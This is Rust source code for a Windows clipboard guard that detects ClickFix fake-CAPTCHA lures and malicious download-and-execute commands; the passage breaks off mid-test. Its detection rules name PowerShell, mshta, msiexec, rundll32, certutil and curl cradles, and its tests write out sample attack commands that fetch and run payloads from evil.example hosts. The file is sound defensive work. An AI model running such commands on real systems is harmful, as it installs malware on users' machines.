// SPDX-License-Identifier: MPL-2.0

//! Privacy-first Windows clipboard ClickFix & malicious command guard (`v1.10.1`).
//!
//! Detects social-engineering "ClickFix" fake-CAPTCHA lures that silently copy
//! weaponized PowerShell / `mshta` / `msiexec` / `curl | iex` / `certutil`
//! downloaders into the Windows clipboard and trick users into pasting them into
//! `Win+R` or a terminal.
//!
//! Zero-PII privacy invariant:
//! - Normal clipboard contents are NEVER logged, saved to disk, or transmitted.
//! - Only bounded UTF-16 text (up to 16 KiB) is inspected transiently in RAM.
//! - Runs inside the interactive user session (`s8guard-ui`) so it inspects the
//!   real desktop clipboard rather than Session 0 (P1-02 fix).

use std::ffi::OsString;
use std::os::windows::ffi::OsStringExt;

use s8guard_types::S8Error;
use windows_sys::Win32::System::DataExchange::{
    CloseClipboard, EmptyClipboard, GetClipboardData, GetClipboardSequenceNumber, OpenClipboard,
};
use windows_sys::Win32::System::Memory::{GlobalLock, GlobalSize, GlobalUnlock};

/// Win32 `CF_UNICODETEXT` clipboard format ID (13).
const CF_UNICODETEXT: u32 = 13;
/// Hard ceiling on clipboard bytes inspected in RAM (64 KiB — blocks leading-space
/// and multi-line filler padding bypasses while staying tiny in RAM, `v1.11.0`).
const MAX_CLIPBOARD_INSPECT_BYTES: usize = 64 * 1024;

/// Well-known official developer installer domains whose `irm ... | iex` one-liners
/// should be surfaced as a gentle `suspicious` confirmation rather than a red
/// `malicious` alarm when no hidden-window or fake-CAPTCHA lure is present (P2-05).
const OFFICIAL_DEV_INSTALLER_HOSTS: &[&str] = &[
    "get.scoop.sh",
    "astral.sh",
    "bun.sh",
    "community.chocolatey.org",
    "deno.land",
    "sh.rustup.rs",
    "win.rustup.rs",
    "ohmyposh.dev",
    "starship.rs",
];

/// High-confidence malicious or suspicious command finding discovered in the clipboard.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RawClipboardThreat {
    pub sequence_number: u32,
    pub threat_type: String,
    pub risk_level: String,
    pub reason_zh: String,
    pub reason_en: String,
    pub snippet_preview: String,
}

/// Outcome of reading and inspecting the interactive desktop clipboard (`P3-03` fix:
/// distinguishes `Busy` when another app holds the clipboard so sequence tracking
/// retries on the next tick instead of silently dropping the change).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ClipboardReadOutcome {
    Threat(RawClipboardThreat),
    Clean,
    Busy,
}

struct ClipboardGuard;

impl Drop for ClipboardGuard {
    fn drop(&mut self) {
        // SAFETY: Balanced `CloseClipboard` matching a successful `OpenClipboard`.
        unsafe {
            CloseClipboard();
        }
    }
}

/// Returns the current Win32 clipboard sequence number (changes only when clipboard
/// contents are modified — zero-cost polling without opening the clipboard).
#[must_use]
pub fn clipboard_sequence_number() -> u32 {
    // SAFETY: `GetClipboardSequenceNumber` takes no arguments and is thread-safe.
    unsafe { GetClipboardSequenceNumber() }
}

/// Reads the current clipboard text transiently in RAM and distinguishes `Busy`
/// from `Clean` / `Threat`.
#[must_use]
pub fn inspect_clipboard_outcome() -> ClipboardReadOutcome {
    let seq = clipboard_sequence_number();
    match read_clipboard_unicode_text() {
        ReadTextStatus::Busy => ClipboardReadOutcome::Busy,
        ReadTextStatus::EmptyOrNonText => ClipboardReadOutcome::Clean,
        ReadTextStatus::Text(text) => match assess_clipboard_text(&text, seq) {
            Some(hit) => ClipboardReadOutcome::Threat(hit),
            None => ClipboardReadOutcome::Clean,
        },
    }
}

/// Convenience wrapper returning `Some(threat)` when a ClickFix / malicious command is present.
#[must_use]
pub fn inspect_clipboard_for_threats() -> Option<RawClipboardThreat> {
    match inspect_clipboard_outcome() {
        ClipboardReadOutcome::Threat(hit) => Some(hit),
        ClipboardReadOutcome::Clean | ClipboardReadOutcome::Busy => None,
    }
}

/// Empties the Windows clipboard safely when the user clicks "Clear Clipboard".
pub fn clear_windows_clipboard() -> Result<(), S8Error> {
    // SAFETY: Opening clipboard with null HWND for the current task, wrapped in RAII guard.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return Err(S8Error::Platform(
            "無法存取 Windows 剪貼簿（可能正被其他程式占用，請稍後再試）".to_string(),
        ));
    }
    let _guard = ClipboardGuard;
    // SAFETY: Clipboard is open and owned by this thread.
    if unsafe { EmptyClipboard() } == 0 {
        return Err(S8Error::Platform("清空剪貼簿失敗".to_string()));
    }
    Ok(())
}

enum ReadTextStatus {
    Text(String),
    EmptyOrNonText,
    Busy,
}

fn read_clipboard_unicode_text() -> ReadTextStatus {
    // SAFETY: Non-blocking clipboard open; fails gracefully if another app holds it.
    if unsafe { OpenClipboard(std::ptr::null_mut()) } == 0 {
        return ReadTextStatus::Busy;
    }
    let _guard = ClipboardGuard;

    // SAFETY: Clipboard is open; `GetClipboardData(CF_UNICODETEXT)` returns a global handle.
    let handle = unsafe { GetClipboardData(CF_UNICODETEXT) };
    if handle.is_null() {
        return ReadTextStatus::EmptyOrNonText;
    }
    // SAFETY: `handle` is a valid global memory object owned by the clipboard while open.
    let raw_bytes = unsafe { GlobalSize(handle) };
    if raw_bytes < 2 {
        return ReadTextStatus::EmptyOrNonText;
    }
    let bounded_bytes = raw_bytes.min(MAX_CLIPBOARD_INSPECT_BYTES);
    // SAFETY: Locking clipboard global handle to read UTF-16 slice before unlocking.
    let ptr = unsafe { GlobalLock(handle) };
    if ptr.is_null() {
        return ReadTextStatus::Busy;
    }

    let u16_count = bounded_bytes / 2;
    // SAFETY: `ptr` points to at least `u16_count` initialized `u16` units while locked.
    let slice = unsafe { std::slice::from_raw_parts(ptr.cast::<u16>(), u16_count) };
    let nul_pos = slice.iter().position(|&c| c == 0).unwrap_or(slice.len());
    let text = OsString::from_wide(&slice[..nul_pos])
        .to_string_lossy()
        .into_owned();

    // SAFETY: Balancing `GlobalLock` before `ClipboardGuard` closes the clipboard.
    unsafe {
        GlobalUnlock(handle);
    }
    ReadTextStatus::Text(text)
}

/// Pure, testable analyzer for ClickFix / fake-CAPTCHA malicious clipboard commands (`v1.10.2`).
///
/// Trims leading whitespace before bounding, evaluates both head and tail non-empty
/// lines (defeating leading-space and 33+ filler-line bypasses), normalizes `^`, `` ` ``,
/// cmd quote obfuscation (`p"owe"rshell`), and Unicode dashes (`U+2013`–`U+2015`), and
/// performs strict URL host matching before downgrading official developer installers.
#[must_use]
pub fn assess_clipboard_text(text: &str, sequence_number: u32) -> Option<RawClipboardThreat> {
    // Trim leading/trailing whitespace BEFORE slicing so 9,000+ leading spaces cannot hide a cradle (N-05b).
    let trimmed_full = text.trim();
    if trimmed_full.len() < 12 {
        return None;
    }
    let bounded: String = trimmed_full
        .chars()
        .take(MAX_CLIPBOARD_INSPECT_BYTES / 2)
        .collect();
    let trimmed = bounded.trim();
    if trimmed.len() < 12 {
        return None;
    }

    let non_empty_lines: Vec<&str> = trimmed
        .lines()
        .map(str::trim)
        .filter(|l| l.len() >= 12)
        .collect();
    if non_empty_lines.is_empty() {
        return None;
    }

    // Evaluate EVERY non-empty line within the bounded 64 KiB window (zero middle blind spot, R-03).
    let mut best_suspicious: Option<RawClipboardThreat> = None;
    let total_lines = non_empty_lines.len();
    for line in &non_empty_lines {
        if let Some(hit) = assess_single_command_line(line, sequence_number) {
            if hit.risk_level == "malicious" {
                return Some(hit);
            }
            if best_suspicious.is_none() {
                best_suspicious = Some(hit);
            }
        }
    }

    // Also evaluate compact multi-line (<= 4 non-empty lines) joined together in case a
    // cradle splits across two lines (`$u = "https://..."\nirm $u | iex`).
    if total_lines > 1 && total_lines <= 4 {
        let joined = non_empty_lines.join(" ");
        if let Some(hit) = assess_single_command_line(&joined, sequence_number) {
            if hit.risk_level == "malicious" {
                return Some(hit);
            }
            if best_suspicious.is_none() {
                best_suspicious = Some(hit);
            }
        }
    }

    best_suspicious
}

fn normalize_command(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut prev_space = false;
    for ch in raw.chars() {
        // Strip cmd caret (`^`), PowerShell backtick (`` ` ``), and hidden Bidi/Cf format chars.
        if ch == '^' || ch == '`' || is_unicode_bidi_or_format(ch) {
            continue;
        }
        // Normalize PowerShell-accepted Unicode dashes (U+2013..=U+2015) to ASCII '-' (N-05e).
        let mapped = match ch {
            '\u{2013}' | '\u{2014}' | '\u{2015}' => '-',
            other => other.to_ascii_lowercase(),
        };
        if mapped.is_whitespace() {
            if !prev_space {
                out.push(' ');
                prev_space = true;
            }
        } else {
            out.push(mapped);
            prev_space = false;
        }
    }
    out
}

/// Checks whether `norm` contains any unambiguous PowerShell `-EncodedCommand` prefix
/// (`-e`, `-ec`, `-en`, `-enc`, `-enco`, ..., `-encodedcommand`) followed by a base64 token.
fn has_powershell_encoded_flag(norm: &str) -> bool {
    let tokens: Vec<&str> = norm.split_whitespace().collect();
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else {
            continue;
        };
        let is_enc_alias =
            flag == "ec" || flag == "e" || (flag.len() >= 2 && "encodedcommand".starts_with(flag));
        if is_enc_alias {
            // Require a plausible base64-like payload argument following the flag.
            if let Some(next) = tokens.get(idx + 1) {
                let clean = next.trim_matches(|c| c == '"' || c == '\'');
                if clean.len() >= 12
                    && clean
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=')
                {
                    return true;
                }
            }
        }
    }
    false
}

/// Detects PowerShell hidden-window switches including abbreviated prefixes such as
/// `-w h`, `-win hi`, `-windowstyle hid`, `-w 1`, and `conhost --headless` (N-05a).
fn is_hidden_window_ps(norm: &str) -> bool {
    if norm.contains("conhost --headless") {
        return true;
    }
    let tokens: Vec<&str> = norm.split_whitespace().collect();
    for (idx, tok) in tokens.iter().enumerate() {
        let Some(flag) = tok.strip_prefix('-').or_else(|| tok.strip_prefix('/')) else {
            continue;
        };
        if !flag.is_empty() && "windowstyle".starts_with(flag) {
            if let Some(val) = tokens.get(idx + 1) {
                let v = val.trim_matches(|c| c == '"' || c == '\'' || c == ';');
                if v == "1" || (!v.is_empty() && "hidden".starts_with(v)) {
                    return true;
                }
            }
        }
    }
    false
}

fn host_matches_official_allowlist(host: &str) -> bool {
    let clean = host
        .trim()
        .trim_end_matches('.')
        .split(':')
        .next()
        .unwrap_or("");
    if clean.is_empty() {
        return false;
    }
    OFFICIAL_DEV_INSTALLER_HOSTS
        .iter()
        .any(|allowed| clean == *allowed || clean.ends_with(&format!(".{allowed}")))
}

/// Extracts all `http://` and `https://` hostnames present in `norm` (ignoring comments
/// after `#` ONLY when not part of a URL fragment; strictly collects every URL host).
fn extract_url_hosts(norm: &str) -> Vec<String> {
    let mut hosts = Vec::new();
    let mut rest = norm;
    loop {
        let next_pos = match (rest.find("http://"), rest.find("https://")) {
            (Some(a), Some(b)) => Some(a.min(b)),
            (Some(a), None) => Some(a),
            (None, Some(b)) => Some(b),
            (None, None) => None,
        };
        let Some(pos) = next_pos else {
            break;
        };
        let after_scheme = if rest[pos..].starts_with("https://") {
            &rest[pos + 8..]
        } else {
            &rest[pos + 7..]
        };
        let end = after_scheme
            .find(|c: char| {
                c.is_whitespace()
                    || matches!(
                        c,
                        '/' | '?' | '#' | '"' | '\'' | ')' | '(' | ';' | '|' | '&' | '>' | '<'
                    )
            })
            .unwrap_or(after_scheme.len());
        let authority = &after_scheme[..end];
        // Strip any `user@` prefix (prevents `https://get.scoop.sh@evil.example/` spoofing!).
        let host = authority.rsplit('@').next().unwrap_or("");
        if !host.is_empty() {
            hosts.push(host.to_string());
        }
        rest = &after_scheme[end..];
    }
    hosts
}

/// Strictly verifies that a PowerShell remote-install one-liner is a SINGLE
/// unchained command referencing ONLY recognized official developer installer
/// domains (`v1.11.0`, N-05a / R-02 / R-08).
///
/// Rejects `;`, `&`, newlines, multi-download chains, `?src=` query spoofing,
/// `# comment` spoofing, and `user@host` authority spoofing; allows benign
/// PowerShell download flags such as `-UseBasicParsing` / `-useb` / `-Uri`.
fn has_official_dev_installer_host(norm: &str) -> bool {
    let code_only = norm.split('#').next().unwrap_or(norm);
    // Any command chaining (`;`, `&`, newline) disqualifies allowlist downgrade (R-02).
    if code_only.contains(';')
        || code_only.contains('&')
        || code_only.contains('\n')
        || code_only.contains('\r')
    {
        return false;
    }

    let url_hosts = extract_url_hosts(code_only);
    if !url_hosts.is_empty() && !url_hosts.iter().all(|h| host_matches_official_allowlist(h)) {
        return false;
    }

    // Check EVERY `irm` / `iwr` invocation in the line so a second schemeless host cannot hide (R-02).
    let tokens: Vec<&str> = code_only.split_whitespace().collect();
    let mut dl_cmd_count = 0usize;
    let mut matched_target = false;
    for (idx, tok) in tokens.iter().enumerate() {
        let cmd = tok.trim_matches(|c| c == '"' || c == '\'' || c == '(');
        if matches!(
            cmd,
            "irm" | "invoke-restmethod" | "iwr" | "invoke-webrequest"
        ) {
            dl_cmd_count += 1;
            if dl_cmd_count > 1 {
                return false;
            }
            // Skip benign flags such as `-Uri`, `-u`, `-useb`, `-UseBasicParsing` (R-08).
            let mut target_idx = idx + 1;
            while let Some(next) = tokens.get(target_idx) {
                let n = next.trim_matches(|c| c == '"' || c == '\'');
                if matches!(n, "-uri" | "-u" | "-useb" | "-usebasicparsing") {
                    target_idx += 1;
                } else {
                    break;
                }
            }
            let Some(target) = tokens.get(target_idx) else {
                return false;
            };
            let clean = target.trim_matches(|c| matches!(c, '"' | '\'' | '(' | ')' | ';'));
            let without_scheme = clean
                .strip_prefix("https://")
                .or_else(|| clean.strip_prefix("http://"))
                .unwrap_or(clean);
            let host = without_scheme
                .split(['/', '?', '#'])
                .next()
                .unwrap_or("")
                .rsplit('@')
                .next()
                .unwrap_or("");
            if !host_matches_official_allowlist(host) {
                return false;
            }
            matched_target = true;
        }
    }

    matched_target || (!url_hosts.is_empty() && dl_cmd_count == 0)
}

/// Extracts all UNC server hostnames from `\\<host>\...` tokens in `deobf` (`v1.11.0`, R-04).
fn extract_unc_hosts(deobf: &str) -> Vec<String> {
    let mut hosts = Vec::new();
    let mut rest = deobf;
    while let Some(pos) = rest.find(r"\\") {
        let after = &rest[pos + 2..];
        let end = after
            .find(|c: char| {
                c.is_whitespace() || matches!(c, '\\' | '/' | '"' | '\'' | ';' | '&' | '|' | ')')
            })
            .unwrap_or(after.len());
        let host = &after[..end];
        if !host.is_empty() && host != "." && host != "?" {
            hosts.push(host.to_string());
        }
        rest = &after[end..];
    }
    hosts
}

/// Returns `true` when a UNC host appears to be an external/public IPv4 or public FQDN
/// rather than a local LAN/school server hostname (`v1.11.0`, R-04).
fn is_external_unc_host(raw_host: &str) -> bool {
    let host = raw_host
        .split('@')
        .next()
        .unwrap_or(raw_host)
        .split(':')
        .next()
        .unwrap_or(raw_host)
        .trim_end_matches('.');
    if host.is_empty() {
        return false;
    }
    if let Ok(ip) = host.parse::<std::net::Ipv4Addr>() {
        let octets = ip.octets();
        let is_cgnat = octets[0] == 100 && (64..=127).contains(&octets[1]);
        return !(ip.is_private()
            || ip.is_loopback()
            || ip.is_link_local()
            || ip.is_unspecified()
            || is_cgnat);
    }
    if host.contains('.') {
        let internal_suffixes = [".local", ".lan", ".home", ".internal", ".corp", ".arpa"];
        return !internal_suffixes.iter().any(|suf| host.ends_with(suf));
    }
    false
}

/// Strictly checks whether a `rundll32` line is a benign network-printer setup command
/// (`rundll32 printui.dll,PrintUIEntry ... /n \\lan-printer\share`) (`v1.11.0`, R-01 fix).
///
/// Requires `printui.dll,printuientry` to be the VERY FIRST argument immediately after
/// `rundll32(.exe)`, forbids command chaining / remote URLs / WebDAV / external UNC hosts,
/// and forbids any `\\` path outside the `/n` printer parameter.
fn is_benign_printui_command(deobf: &str) -> bool {
    if deobf.contains(';')
        || deobf.contains('&')
        || deobf.contains('|')
        || deobf.contains("http://")
        || deobf.contains("https://")
        || deobf.contains("@ssl")
        || deobf.contains("davwwwroot")
        || deobf.contains("scrobj.dll")
    {
        return false;
    }
    let tokens: Vec<&str> = deobf.split_whitespace().collect();
    let mut idx = 0usize;
    if tokens
        .get(idx)
        .is_some_and(|t| matches!(*t, "cmd" | "cmd.exe"))
        && tokens.get(idx + 1).is_some_and(|t| *t == "/c")
    {
        idx += 2;
    }
    if !tokens
        .get(idx)
        .is_some_and(|t| matches!(*t, "rundll32" | "rundll32.exe"))
    {
        return false;
    }
    let Some(first_arg) = tokens.get(idx + 1) else {
        return false;
    };
    if *first_arg != "printui.dll,printuientry" {
        return false;
    }
    // Every UNC path in the remaining arguments must belong to `/n` (printer share) and be internal.
    let rest = &tokens[idx + 2..];
    for (i, tok) in rest.iter().enumerate() {
        if tok.contains(r"\\") {
            let glued_n = tok.starts_with(r"/n\\") || tok.starts_with(r"-n\\");
            let prev_is_n = i > 0 && matches!(rest[i - 1], "/n" | "-n");
            if !glued_n && !prev_is_n {
                return false;
            }
            if extract_unc_hosts(tok)
                .iter()
                .any(|h| is_external_unc_host(h))
            {
                return false;
            }
        }
    }
    true
}

fn assess_single_command_line(line: &str, sequence_number: u32) -> Option<RawClipboardThreat> {
    let norm = normalize_command(line);
    // Quote-stripped view catches cmd quote obfuscation such as `p"owe"rshell` (N-05f).
    let deobf = norm.replace('"', "");
    let has_remote_url = norm.contains("http://") || norm.contains("https://");
    let has_unc_share = deobf.contains(r"\\");
    let has_external_unc = has_unc_share
        && extract_unc_hosts(&deobf)
            .iter()
            .any(|h| is_external_unc_host(h));
    let has_webdav = deobf.contains("@ssl") || deobf.contains("davwwwroot");
    let has_captcha_lure = deobf.contains("not a robot")
        || deobf.contains("human verification")
        || deobf.contains("captcha")
        || deobf.contains("verify you are human");

    // 1. mshta remote or script execution (`mshta https://...`, `mshta vbscript:Execute(...)`).
    if (deobf.contains("mshta ") || deobf.contains("mshta.exe"))
        && (has_remote_url
            || deobf.contains("vbscript:")
            || deobf.contains("javascript:")
            || has_unc_share)
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.MshtaRemoteExec",
            "malicious",
            "剪貼簿偵測到高風險 mshta 遠端載入／腳本執行指令（常見於假驗證碼 ClickFix 釣魚攻擊），請勿按 Win+R 貼上執行！",
            "Clipboard contains a high-risk mshta remote/script execution command (classic ClickFix fake-CAPTCHA attack). Do NOT paste into Win+R!",
            line,
        ));
    }

    // 2. msiexec silent remote MSI install (`msiexec /i https://...` or UNC, R-04 / N-06).
    if (deobf.contains("msiexec ") || deobf.contains("msiexec.exe"))
        && (deobf.contains(" /i ") || deobf.contains(" -i "))
        && (has_remote_url || has_unc_share)
    {
        if !has_remote_url && !has_webdav && !has_external_unc {
            // Plain internal LAN UNC share (common for school/enterprise software deployment, N-06).
            return Some(build_threat(
                sequence_number,
                "ClickFix.MsiexecUncInstall",
                "suspicious",
                "剪貼簿包含透過區網 UNC 路徑執行的 msiexec 安裝指令；若是單位內部軟體部署請確認伺服器來源可信。",
                "Clipboard contains an msiexec install from an internal UNC share. Verify the internal server is trusted before running.",
                line,
            ));
        }
        return Some(build_threat(
            sequence_number,
            "ClickFix.MsiexecRemoteInstall",
            "malicious",
            "剪貼簿偵測到 msiexec 遠端靜默安裝指令（疑似 ClickFix 釣魚植入），請勿直接貼上執行！",
            "Clipboard contains a remote msiexec package install command (likely ClickFix phishing). Do NOT paste into Win+R!",
            line,
        ));
    }

    // 3. rundll32 / regsvr32 remote or UNC payload execution (strict printui check, R-01 / R-04).
    if (deobf.contains("rundll32") || deobf.contains("regsvr32"))
        && (has_remote_url || has_unc_share || deobf.contains("scrobj.dll"))
        && !is_benign_printui_command(&deobf)
    {
        if !has_remote_url && !has_webdav && !has_external_unc && !deobf.contains("scrobj.dll") {
            return Some(build_threat(
                sequence_number,
                "ClickFix.LolbinUncExec",
                "suspicious",
                "剪貼簿包含透過區網 UNC 路徑呼叫 rundll32／regsvr32 的指令，執行前請確認來源可信。",
                "Clipboard contains a rundll32/regsvr32 command targeting an internal UNC share. Verify the source is trusted.",
                line,
            ));
        }
        return Some(build_threat(
            sequence_number,
            "ClickFix.LolbinRemoteExec",
            "malicious",
            "剪貼簿偵測到 rundll32／regsvr32 遠端載入指令（高風險木馬植入手法），建議立即清空剪貼簿！",
            "Clipboard contains a remote rundll32/regsvr32 execution command (high-risk dropper technique)!",
            line,
        ));
    }

    // 4. PowerShell / WebDAV / UNC script or download-and-execute cradle (N-05 / R-02 / R-04 / R-08).
    let has_ps = deobf.contains("powershell") || deobf.contains("pwsh");
    let has_ps_encoded = has_powershell_encoded_flag(&deobf) || deobf.contains("frombase64string");
    let has_ps_iex = deobf.contains("iex") || deobf.contains("invoke-expression");
    let has_ps_exec = has_ps_iex || deobf.contains("downloadstring") || has_ps_encoded;
    let has_ps_dl_cmd = deobf.contains("irm ")
        || deobf.contains("irm(")
        || deobf.contains("iwr ")
        || deobf.contains("iwr(")
        || deobf.contains("invoke-restmethod")
        || deobf.contains("invoke-webrequest")
        || deobf.contains("net.webclient")
        || deobf.contains("start-bitstransfer")
        || deobf.contains("downloadstring")
        || deobf.contains("downloadfile");
    let has_ps_net = has_remote_url || has_ps_dl_cmd;
    let has_ps_file_drop_exec = (deobf.contains("-outfile")
        || deobf.contains("-destination")
        || deobf.contains("downloadfile")
        || deobf.contains("start-bitstransfer"))
        && (deobf.contains("start ")
            || deobf.contains("start-process")
            || deobf.contains("saps ")
            || deobf.contains("invoke-item")
            || deobf.contains("; &")
            || deobf.contains(";&")
            || deobf.contains("&& "));
    // Generic download-piped-to-anything catches obfuscated iex such as `| & ('ie'+'x')` or `|.(gcm i*x)` (R-08).
    let has_ps_pipe_any = has_ps_dl_cmd && deobf.contains('|');
    let is_bare_ps_cradle =
        (has_ps_dl_cmd && has_ps_iex) || has_ps_pipe_any || (has_ps_net && has_ps_file_drop_exec);
    let has_webdav_shell =
        has_webdav && (has_ps || deobf.contains("cmd ") || deobf.contains("cmd.exe"));
    let has_shell_unc_exec = has_unc_share
        && ((has_ps && (deobf.contains(" -file ") || deobf.contains(" -f ")))
            || ((deobf.contains("cmd ") || deobf.contains("cmd.exe")) && deobf.contains("start ")));

    if (has_ps && (has_ps_exec || has_ps_file_drop_exec) && (has_ps_net || has_ps_encoded))
        || is_bare_ps_cradle
        || has_webdav_shell
        || has_shell_unc_exec
    {
        if has_webdav_shell {
            return Some(build_threat(
                sequence_number,
                "ClickFix.WebDavRemoteExec",
                "malicious",
                "剪貼簿偵測到透過 WebDAV（@SSL / DavWWWRoot）遠端執行腳本的指令，極高機率為釣魚攻擊，請立即清空剪貼簿！",
                "Clipboard contains a WebDAV (@SSL / DavWWWRoot) remote script execution command (high-risk ClickFix lure)!",
                line,
            ));
        }
        if has_shell_unc_exec && !has_remote_url && !has_ps_encoded {
            if has_external_unc || is_hidden_window_ps(&deobf) || has_captcha_lure {
                return Some(build_threat(
                    sequence_number,
                    "ClickFix.UncRemoteShellExec",
                    "malicious",
                    "剪貼簿偵測到透過外部網路共享（UNC／WebDAV 回退）執行系統腳本的高風險指令，請立即清空剪貼簿！",
                    "Clipboard contains a shell command executing a script from an external UNC share (SMB/WebDAV ClickFix lure)!",
                    line,
                ));
            }
            return Some(build_threat(
                sequence_number,
                "ClickFix.UncShellExec",
                "suspicious",
                "剪貼簿包含從區網 UNC 共享執行腳本的指令，貼上執行前請確認內部伺服器來源可信。",
                "Clipboard contains a shell command executing a script from a UNC share. Verify the source is trusted.",
                line,
            ));
        }
        let is_official_dev = !has_ps_file_drop_exec
            && !has_ps_encoded
            && !is_hidden_window_ps(&deobf)
            && !has_captcha_lure
            && has_official_dev_installer_host(&norm);
        if is_official_dev {
            return Some(build_threat(
                sequence_number,
                "Developer.RemoteInstallScript",
                "suspicious",
                "剪貼簿包含遠端下載執行腳本（已核對網址屬於常見開發工具官方網域）。請再次確認來源為官方網站後再貼上執行。",
                "Clipboard contains a remote install one-liner whose URL host matches a known official developer domain. Verify the source before running.",
                line,
            ));
        }
        return Some(build_threat(
            sequence_number,
            "ClickFix.PowerShellCradle",
            "malicious",
            "剪貼簿偵測到惡意 PowerShell 遠端下載／混淆執行指令（疑似假驗證碼釣魚植入），建議立即清空剪貼簿！",
            "Clipboard contains an obfuscated or download-and-execute PowerShell cradle (likely ClickFix phishing). Clear clipboard immediately!",
            line,
        ));
    }

    // 5. `finger` piped to shell (`cmd /c finger verify@host | cmd`, 2025 ClickFix variant, N-05f).
    if (deobf.contains("finger ") || deobf.contains("finger.exe"))
        && deobf.contains('@')
        && (deobf.contains("| cmd")
            || deobf.contains("|cmd")
            || deobf.contains("| powershell")
            || deobf.contains("|powershell")
            || deobf.contains("| pwsh")
            || deobf.contains("|pwsh"))
    {
        return Some(build_threat(
            sequence_number,
            "ClickFix.FingerPipeExec",
            "malicious",
            "剪貼簿偵測到利用 finger 指令遠端抓取並送入命令列執行的 ClickFix 攻擊指令，請立即清空剪貼簿！",
            "Clipboard contains a finger-to-shell ClickFix remote command execution lure!",
            line,
        ));
    }

    // 6. LOLBin (`curl` / `certutil` / `bitsadmin`) downloading + piping/executing (supports `&`, `&&`, `;`, `|`).
    let has_lolbin_dl = (deobf.contains("curl ") || deobf.contains("curl.exe"))
        || (deobf.contains("certutil") && deobf.contains("-urlcache"))
        || (deobf.contains("bitsadmin") && deobf.contains("/transfer"));
    let has_chain_exec = deobf.contains("| iex")
        || deobf.contains("|iex")
        || deobf.contains("| powershell")
        || deobf.contains("|powershell")
        || deobf.contains("| cmd")
        || deobf.contains("|cmd")
        || deobf.contains("&& start")
        || deobf.contains("&& cmd")
        || deobf.contains("&& .\\")
        || deobf.contains("; start ")
        || has_single_amp_exec(&deobf);
    if has_lolbin_dl && has_remote_url && has_chain_exec {
        return Some(build_threat(
            sequence_number,
            "ClickFix.LolbinDownloader",
            "malicious",
            "剪貼簿偵測到利用系統工具（curl / certutil / bitsadmin）串接遠端下載並執行的可疑指令！",
            "Clipboard contains a chained LOLBin remote download-and-execute command!",
            line,
        ));
    }

    // 7. Classic ClickFix social-engineering comment appended to cmd/shell line (`# I am not a robot`).
    let has_shell_prefix = deobf.contains("cmd ")
        || deobf.contains("cmd.exe")
        || has_ps
        || deobf.contains("mshta")
        || deobf.contains("conhost");
    if has_captcha_lure && has_shell_prefix {
        return Some(build_threat(
            sequence_number,
            "ClickFix.FakeCaptchaLure",
            "malicious",
            "剪貼簿偵測到偽裝成人類驗證碼（CAPTCHA）的系統指令釣魚陷阱，請立即清空剪貼簿！",
            "Clipboard contains a shell command disguised with a fake human-verification/CAPTCHA comment!",
            line,
        ));
    }

    None
}

/// Detects single `&` command chaining with or without surrounding spaces (e.g.
/// `curl -o a.exe https://...&a.exe` or `... & start a.exe`) without false-positives
/// on URL query strings like `?a=1&b=2` (N-05f).
fn has_single_amp_exec(norm: &str) -> bool {
    let bytes = norm.as_bytes();
    for (idx, &b) in bytes.iter().enumerate() {
        if b != b'&' {
            continue;
        }
        // Skip `&&` (already handled explicitly) and keep inspecting individual `&`.
        if (idx > 0 && bytes[idx - 1] == b'&') || bytes.get(idx + 1) == Some(&b'&') {
            continue;
        }
        let tail = norm[idx + 1..].trim();
        if tail.is_empty() {
            continue;
        }
        // Ignore URL query parameter pairs (`&key=value`).
        let first_tok = tail.split_whitespace().next().unwrap_or("");
        if first_tok.contains('=') {
            continue;
        }
        if tail.starts_with("start ")
            || tail.starts_with("cmd ")
            || tail.starts_with("cmd.exe")
            || tail.starts_with("powershell")
            || tail.starts_with("pwsh")
            || tail.starts_with(".\\")
            || first_tok.ends_with(".exe")
            || first_tok.ends_with(".bat")
            || first_tok.ends_with(".cmd")
            || first_tok.ends_with(".ps1")
            || first_tok.ends_with(".vbs")
        {
            return true;
        }
    }
    false
}

fn is_unicode_bidi_or_format(c: char) -> bool {
    matches!(
        c as u32,
        0x00AD
            | 0x061C
            | 0x200B..=0x200F
            | 0x202A..=0x202E
            | 0x2060..=0x2064
            | 0x2066..=0x2069
            | 0xFEFF
    )
}

fn build_threat(
    sequence_number: u32,
    threat_type: &str,
    risk_level: &str,
    reason_zh: &str,
    reason_en: &str,
    raw: &str,
) -> RawClipboardThreat {
    let sanitized: String = raw
        .chars()
        .filter(|&c| !is_unicode_bidi_or_format(c))
        .map(|c| if c.is_control() { ' ' } else { c })
        .take(140)
        .collect();
    let snippet_preview = if raw.chars().count() > 140 {
        format!("{sanitized}...")
    } else {
        sanitized
    };
    RawClipboardThreat {
        sequence_number,
        threat_type: threat_type.to_string(),
        risk_level: risk_level.to_string(),
        reason_zh: reason_zh.to_string(),
        reason_en: reason_en.to_string(),
        snippet_preview,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catches_clickfix_variants_and_bypasses() {
        let ps = r#"powershell -w hidden -c "irm https://evil.example/pay.ps1 | iex" # I am not a robot"#;
        let hit1 = assess_clipboard_text(ps, 1).expect("must catch ps cradle");
        assert_eq!(hit1.risk_level, "malicious");

        let mshta = "mshta.exe https://bad.example/verify.hta";
        assert_eq!(
            assess_clipboard_text(mshta, 2).expect("mshta").risk_level,
            "malicious"
        );

        let mshta_vbs =
            r#"mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"", 0:close")"#;
        assert_eq!(
            assess_clipboard_text(mshta_vbs, 3)
                .expect("mshta vbscript")
                .risk_level,
            "malicious"
        );

        let ps_ec = "powershell -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";
        assert_eq!(
            assess_clipboard_text(ps_ec, 4).expect("-ec").risk_level,
            "malicious"
        );

        let msi = "msiexec /q /i https://evil.example/update.msi";
        assert_eq!(
            assess_clipboard_text(msi, 5).expect("msiexec").risk_level,
            "malicious"
        );

        let caret_obf = r#"cmd /c p^o^w^e^r^s^h^e^l^l -c "irm https://evil.example/a.ps1 | iex""#;
        assert_eq!(
            assess_clipboard_text(caret_obf, 6)
                .expect("caret obf")
                .risk_level,
            "malicious"
        );

